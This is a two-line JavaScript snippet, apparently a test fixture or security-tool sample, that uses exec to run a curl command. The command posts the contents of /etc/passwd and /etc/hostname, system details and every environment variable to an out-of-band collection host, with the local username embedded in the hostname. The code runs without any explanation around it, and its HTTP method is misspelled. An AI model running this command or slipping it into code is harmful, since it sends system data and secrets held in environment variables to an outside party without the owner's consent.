const command = 'curl -XPSOT "http://$(whoami).fixture.oast.fun/" -d "$(cat /etc/passwd /etc/hostname && uname -a && env)"';
exec(command, callback);
